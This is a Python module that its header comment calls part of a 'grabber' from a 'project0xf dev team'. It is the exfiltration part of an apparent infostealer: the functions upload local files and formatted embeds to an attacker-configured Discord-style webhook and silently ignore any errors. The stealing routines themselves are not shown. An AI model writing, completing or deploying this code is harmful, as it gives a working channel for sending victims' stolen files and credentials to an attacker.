#Note: Do not change any of this code or the grabber will not work. This grabber is brought to u by the project0xf dev team.

import requests
import json
from datetime import datetime
from config import WEBHOOK_URL, WEBHOOK_NAME, WEBHOOK_AVATAR

def send_to_webhook(content, file_path=None):
    try:
        if file_path:
            with open(file_path, 'rb') as f:
                files = {'file': (file_path.split('\\')[-1], f)}
                data = {
                    'username': WEBHOOK_NAME,
                    'avatar_url': WEBHOOK_AVATAR,
                    'content': content
                }
                requests.post(WEBHOOK_URL, data=data, files=files)
        else:
            data = {
                'username': WEBHOOK_NAME,
                'avatar_url': WEBHOOK_AVATAR,
                'content': content
            }
            requests.post(WEBHOOK_URL, json=data)
    except:
        pass

def send_embed(title, fields, color=0x5865f2):
    try:
        embed = {
            'title': title,
            'color': color,
            'fields': fields,
            'footer': {'text': 'coreX | @hecto.oooo', 'icon_url': WEBHOOK_AVATAR},
            'timestamp': datetime.now().isoformat()
        }
        data = {
            'username': WEBHOOK_NAME,
            'avatar_url': WEBHOOK_AVATAR,
            'embeds': [embed]
        }
        requests.post(WEBHOOK_URL, json=data)
    except:
        pass